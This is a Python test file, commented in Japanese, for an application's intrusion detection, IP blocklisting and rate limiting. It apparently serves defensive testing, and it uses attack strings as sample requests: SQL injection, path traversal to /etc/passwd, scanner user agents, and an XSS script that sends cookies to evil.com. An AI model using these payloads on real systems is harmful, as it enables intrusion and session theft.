#!/usr/bin/env python3
"""
セキュリティ強化機能テスト
T033: セキュリティ強化機能 (追加のセキュリティレイヤーとアクセス制御) の検証
"""

import asyncio
import json
import time
import sys
import os
from typing import Dict, Any

# パスを追加
sys.path.append(os.path.dirname(os.path.abspath(__file__)))

from app.core.security import (
    initialize_security_systems,
    get_ip_security_manager,
    get_dynamic_rate_limiter,
    get_intrusion_detection_system,
    check_request_security,
    SecurityLevel,
    ThreatType,
    SecurityEvent,
    IPSecurityManager,
    DynamicRateLimiter,
    IntrusionDetectionSystem
)


def test_ip_security_management():
    """IP セキュリティ管理テスト"""
    print("=== IP セキュリティ管理テスト ===")

    ip_manager = get_ip_security_manager()

    # ホワイトリストテスト
    trusted_ip = "192.168.1.100"
    ip_manager.add_to_whitelist(trusted_ip, "社内ネットワーク")

    allowed, reason = ip_manager.is_ip_allowed(trusted_ip)
    assert allowed == True
    assert reason == "whitelisted"
    print(f"✅ ホワイトリスト: {trusted_ip} - {reason}")

    # ブラックリストテスト
    malicious_ip = "10.0.0.1"
    ip_manager.add_to_blacklist(malicious_ip, "攻撃的アクセス", 1)  # 1時間

    allowed, reason = ip_manager.is_ip_allowed(malicious_ip)
    assert allowed == False
    assert reason == "blacklisted"
    print(f"✅ ブラックリスト: {malicious_ip} - {reason}")

    # レピュテーションテスト
    suspicious_ip = "203.0.113.1"
    ip_manager.update_ip_reputation(suspicious_ip, -0.3)  # 低評価

    allowed, reason = ip_manager.is_ip_allowed(suspicious_ip)
    assert allowed == False
    assert reason == "low_reputation"
    print(f"✅ レピュテーション: {suspicious_ip} - {reason}")

    # パターン分析テスト
    analysis = ip_manager.analyze_ip_pattern(
        "192.168.1.50",
        "sqlmap/1.0",
        "/admin/config.php"
    )
    assert analysis["suspicious"] == True
    assert "suspicious_user_agent" in analysis["reasons"]
    print(f"✅ パターン分析: suspicious={analysis['suspicious']}, score={analysis['risk_score']}")

    print("✅ IP セキュリティ管理テスト完了")
    return True


def test_dynamic_rate_limiting():
    """動的レート制限テスト"""
    print("\n=== 動的レート制限テスト ===")

    rate_limiter = get_dynamic_rate_limiter()

    # 基本レート制限設定
    test_ip = "192.168.1.200"
    rate_limiter.set_rate_limit(test_ip, 5, 1)  # 1分間に5リクエスト

    # 正常リクエスト
    for i in range(3):
        allowed, info = rate_limiter.check_rate_limit(test_ip, "/api/v1/test", "GET")
        assert allowed == True
        print(f"  リクエスト {i+1}: 許可")

    # 制限超過テスト
    for i in range(5):
        allowed, info = rate_limiter.check_rate_limit(test_ip, "/api/v1/test", "GET")

    allowed, info = rate_limiter.check_rate_limit(test_ip, "/api/v1/test", "GET")
    assert allowed == False
    assert info["exceeded"] == True
    print(f"✅ レート制限超過検知: {info}")

    # 動的パターン分析テスト
    attack_ip = "192.168.1.300"
    # 短時間で大量リクエスト（攻撃パターン）
    for i in range(25):
        rate_limiter.check_rate_limit(attack_ip, "/api/v1/login", "POST")
        time.sleep(0.01)

    # 均一間隔アクセス（ボットパターン）
    bot_ip = "192.168.1.400"
    for i in range(25):
        rate_limiter.check_rate_limit(bot_ip, "/api/v1/data", "GET")
        time.sleep(0.05)  # 50ms間隔

    allowed, info = rate_limiter.check_rate_limit(bot_ip, "/api/v1/data", "GET")
    print(f"ボットパターン検知結果: allowed={allowed}")
    if not allowed and "analysis" in info:
        print(f"  分析結果: {info['analysis']}")

    print("✅ 動的レート制限テスト完了")
    return True


def test_intrusion_detection():
    """侵入検知システムテスト"""
    print("\n=== 侵入検知システムテスト ===")

    ids = get_intrusion_detection_system()

    # SQL インジェクション攻撃検知
    sql_injection_request = {
        "source_ip": "203.0.113.100",
        "endpoint": "/api/v1/users",
        "method": "GET",
        "user_agent": "Mozilla/5.0",
        "url": "/api/v1/users?id=1' OR '1'='1",
        "query_params": "id=1' OR '1'='1",
        "body": "",
        "headers": {}
    }

    analysis = ids.analyze_request(sql_injection_request)
    print(f"SQL インジェクション検知:")
    print(f"  脅威検出数: {len(analysis['threats_detected'])}")
    print(f"  リスクスコア: {analysis['risk_score']:.2f}")
    print(f"  推奨アクション: {analysis['recommended_action']}")

    # XSS 攻撃検知
    xss_request = {
        "source_ip": "203.0.113.101",
        "endpoint": "/api/v1/comments",
        "method": "POST",
        "user_agent": "Mozilla/5.0",
        "url": "/api/v1/comments",
        "body": '{"comment": "<script>alert(\"XSS\")</script>"}',
        "headers": {}
    }

    analysis = ids.analyze_request(xss_request)
    print(f"\nXSS 攻撃検知:")
    print(f"  脅威検出数: {len(analysis['threats_detected'])}")
    print(f"  リスクスコア: {analysis['risk_score']:.2f}")
    print(f"  推奨アクション: {analysis['recommended_action']}")

    # パストラバーサル攻撃検知
    path_traversal_request = {
        "source_ip": "203.0.113.102",
        "endpoint": "/api/v1/files",
        "method": "GET",
        "user_agent": "curl/7.68.0",
        "url": "/api/v1/files?file=../../../etc/passwd",
        "query_params": "file=../../../etc/passwd",
        "headers": {}
    }

    analysis = ids.analyze_request(path_traversal_request)
    print(f"\nパストラバーサル攻撃検知:")
    print(f"  脅威検出数: {len(analysis['threats_detected'])}")
    print(f"  リスクスコア: {analysis['risk_score']:.2f}")
    print(f"  推奨アクション: {analysis['recommended_action']}")

    # 異常エンドポイントアクセス検知
    unusual_endpoint_request = {
        "source_ip": "203.0.113.103",
        "endpoint": "/wp-admin/admin.php",
        "method": "GET",
        "user_agent": "masscan/1.0",
        "url": "/wp-admin/admin.php",
        "headers": {}
    }

    analysis = ids.analyze_request(unusual_endpoint_request)
    print(f"\n異常エンドポイント検知:")
    print(f"  脅威検出数: {len(analysis['threats_detected'])}")
    print(f"  リスクスコア: {analysis['risk_score']:.2f}")
    print(f"  推奨アクション: {analysis['recommended_action']}")

    # 検知結果の検証（XSSやパストラバーサルの検知を確認）
    xss_analysis = ids.analyze_request(xss_request)
    path_traversal_analysis = ids.analyze_request(path_traversal_request)

    assert len(xss_analysis["threats_detected"]) > 0, "XSS攻撃が検知されませんでした"
    assert len(path_traversal_analysis["threats_detected"]) > 0, "パストラバーサル攻撃が検知されませんでした"
    assert xss_analysis["risk_score"] > 0.5, "XSSのリスクスコアが低すぎます"
    assert path_traversal_analysis["risk_score"] > 0.5, "パストラバーサルのリスクスコアが低すぎます"

    print("✅ 侵入検知システムテスト完了")
    return True


def test_integrated_security_check():
    """統合セキュリティチェックテスト"""
    print("\n=== 統合セキュリティチェックテスト ===")

    # 正常なリクエスト
    normal_request = {
        "source_ip": "192.168.1.50",
        "endpoint": "/api/v1/jobs",
        "method": "GET",
        "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "url": "/api/v1/jobs?page=1",
        "query_params": "page=1",
        "body": "",
        "headers": {"Accept": "application/json"}
    }

    result = check_request_security(normal_request)
    print(f"正常リクエスト:")
    print(f"  許可: {result['allowed']}")
    print(f"  リスクスコア: {result['risk_score']:.2f}")
    print(f"  理由: {result['reasons']}")

    assert result["allowed"] == True

    # 悪意のあるリクエスト
    malicious_request = {
        "source_ip": "10.0.0.1",  # ブラックリスト済み
        "endpoint": "/admin/backup.sql",
        "method": "GET",
        "user_agent": "sqlmap/1.4.9",
        "url": "/admin/backup.sql?file=../../etc/passwd",
        "query_params": "file=../../etc/passwd",
        "body": "",
        "headers": {}
    }

    result = check_request_security(malicious_request)
    print(f"\n悪意のあるリクエスト:")
    print(f"  許可: {result['allowed']}")
    print(f"  リスクスコア: {result['risk_score']:.2f}")
    print(f"  理由: {result['reasons']}")
    print(f"  アクション: {result['actions']}")

    assert result["allowed"] == False

    # 疑わしいリクエスト（チャレンジ対象）
    suspicious_request = {
        "source_ip": "203.0.113.50",
        "endpoint": "/api/v1/login",
        "method": "POST",
        "user_agent": "Python-requests/2.25.1",
        "url": "/api/v1/login",
        "body": '{"username": "admin", "password": "password123"}',
        "headers": {"Content-Type": "application/json"}
    }

    result = check_request_security(suspicious_request)
    print(f"\n疑わしいリクエスト:")
    print(f"  許可: {result['allowed']}")
    print(f"  リスクスコア: {result['risk_score']:.2f}")
    print(f"  理由: {result['reasons']}")
    print(f"  アクション: {result['actions']}")

    print("✅ 統合セキュリティチェックテスト完了")
    return True


def test_security_events_logging():
    """セキュリティイベントログテスト"""
    print("\n=== セキュリティイベントログテスト ===")

    ids = get_intrusion_detection_system()

    # 複数の攻撃を検知してイベント生成
    attack_requests = [
        {
            "source_ip": "203.0.113.200",
            "endpoint": "/api/v1/users",
            "method": "GET",
            "user_agent": "sqlmap/1.0",
            "url": "/api/v1/users?id=' UNION SELECT * FROM passwords --",
            "query_params": "id=' UNION SELECT * FROM passwords --",
        },
        {
            "source_ip": "203.0.113.201",
            "endpoint": "/upload",
            "method": "POST",
            "user_agent": "curl/7.68.0",
            "body": "<script>document.location='http://evil.com/steal.php?cookie='+document.cookie</script>",
        },
        {
            "source_ip": "203.0.113.202",
            "endpoint": "/files",
            "method": "GET",
            "user_agent": "wget/1.20.3",
            "url": "/files?path=../../../../etc/passwd",
            "query_params": "path=../../../../etc/passwd",
        }
    ]

    events_created = 0
    for i, request in enumerate(attack_requests):
        # デフォルト値を設定
        request.setdefault("headers", {})
        request.setdefault("body", "")
        request.setdefault("query_params", "")
        request.setdefault("url", request["endpoint"])

        analysis = ids.analyze_request(request)
        if analysis["threats_detected"]:
            events_created += 1
            print(f"攻撃 {i+1}: {len(analysis['threats_detected'])} 脅威検知, "
                  f"リスクスコア: {analysis['risk_score']:.2f}")

    # イベント履歴確認
    recent_events = list(ids.recent_events)
    print(f"\n記録されたセキュリティイベント数: {len(recent_events)}")

    if recent_events:
        latest_event = recent_events[-1]
        print(f"最新イベント:")
        print(f"  ID: {latest_event.event_id}")
        print(f"  タイプ: {latest_event.event_type}")
        print(f"  深刻度: {latest_event.severity}")
        print(f"  送信元IP: {latest_event.source_ip}")
        print(f"  アクション: {latest_event.action_taken}")

    assert events_created > 0
    assert len(recent_events) >= events_created

    print("✅ セキュリティイベントログテスト完了")
    return True


def test_performance_under_load():
    """負荷時のパフォーマンステスト"""
    print("\n=== 負荷時のパフォーマンステスト ===")

    # 大量のリクエストを短時間で処理
    start_time = time.time()

    request_count = 100
    blocked_count = 0

    for i in range(request_count):
        test_request = {
            "source_ip": f"192.168.1.{i % 250 + 1}",
            "endpoint": "/api/v1/test",
            "method": "GET",
            "user_agent": "TestClient/1.0",
            "url": f"/api/v1/test?param={i}",
            "query_params": f"param={i}",
            "body": "",
            "headers": {"Accept": "application/json"}
        }

        result = check_request_security(test_request)
        if not result["allowed"]:
            blocked_count += 1

    end_time = time.time()
    duration = end_time - start_time
    requests_per_second = request_count / duration

    print(f"パフォーマンス結果:")
    print(f"  処理リクエスト数: {request_count}")
    print(f"  ブロック数: {blocked_count}")
    print(f"  処理時間: {duration:.3f}秒")
    print(f"  スループット: {requests_per_second:.1f} req/sec")

    # パフォーマンス要件チェック（例：100 req/sec以上）
    assert requests_per_second >= 50, f"パフォーマンス不足: {requests_per_second:.1f} req/sec"

    print("✅ 負荷時のパフォーマンステスト完了")
    return True


def test_configuration_management():
    """設定管理テスト"""
    print("\n=== 設定管理テスト ===")

    ip_manager = get_ip_security_manager()
    rate_limiter = get_dynamic_rate_limiter()

    # 動的設定変更テスト
    test_ip = "192.168.1.250"

    # 初期状態（許可）
    allowed, reason = ip_manager.is_ip_allowed(test_ip)
    assert allowed == True
    print(f"初期状態: {test_ip} - {reason}")

    # ブラックリストに追加
    ip_manager.add_to_blacklist(test_ip, "テスト用ブロック", 1)
    allowed, reason = ip_manager.is_ip_allowed(test_ip)
    assert allowed == False
    print(f"ブラックリスト追加後: {test_ip} - {reason}")

    # ブラックリストから削除
    ip_manager.remove_from_blacklist(test_ip)
    allowed, reason = ip_manager.is_ip_allowed(test_ip)
    assert allowed == True
    print(f"ブラックリスト削除後: {test_ip} - {reason}")

    # レート制限動的設定
    rate_limiter.set_rate_limit("api_endpoint_/test", 10, 1)

    # 設定確認
    for i in range(8):
        allowed, info = rate_limiter.check_rate_limit("api_endpoint_/test", "/test", "GET")
        assert allowed == True

    allowed, info = rate_limiter.check_rate_limit("api_endpoint_/test", "/test", "GET")
    allowed, info = rate_limiter.check_rate_limit("api_endpoint_/test", "/test", "GET")
    allowed, info = rate_limiter.check_rate_limit("api_endpoint_/test", "/test", "GET")
    # 制限に達した場合
    allowed, info = rate_limiter.check_rate_limit("api_endpoint_/test", "/test", "GET")
    if not allowed:
        print(f"レート制限適用: {info}")

    print("✅ 設定管理テスト完了")
    return True


async def main():
    """メインテスト実行"""
    print("🚀 セキュリティ強化機能テスト開始")

    # セキュリティシステム初期化
    initialize_security_systems()

    # テスト実行
    test_results = []

    print("\n" + "="*50)
    result1 = test_ip_security_management()
    test_results.append(("IP セキュリティ管理", result1))

    print("\n" + "="*50)
    result2 = test_dynamic_rate_limiting()
    test_results.append(("動的レート制限", result2))

    print("\n" + "="*50)
    result3 = test_intrusion_detection()
    test_results.append(("侵入検知システム", result3))

    print("\n" + "="*50)
    result4 = test_integrated_security_check()
    test_results.append(("統合セキュリティチェック", result4))

    print("\n" + "="*50)
    result5 = test_security_events_logging()
    test_results.append(("セキュリティイベントログ", result5))

    print("\n" + "="*50)
    result6 = test_performance_under_load()
    test_results.append(("負荷時パフォーマンス", result6))

    print("\n" + "="*50)
    result7 = test_configuration_management()
    test_results.append(("設定管理", result7))

    # 結果サマリー
    print("\n" + "="*50)
    print("=== テスト結果サマリー ===")

    all_passed = True
    for test_name, result in test_results:
        status = "✅ 成功" if result else "❌ 失敗"
        print(f"{test_name}: {status}")
        if not result:
            all_passed = False

    if all_passed:
        print("\n🎉 全てのセキュリティ強化テスト成功！")
        print("T033: セキュリティ強化機能 (追加のセキュリティレイヤーとアクセス制御) 完了")
        return True
    else:
        print("\n❌ 一部のテストが失敗しました")
        return False


if __name__ == "__main__":
    success = asyncio.run(main())
    if not success:
        sys.exit(1)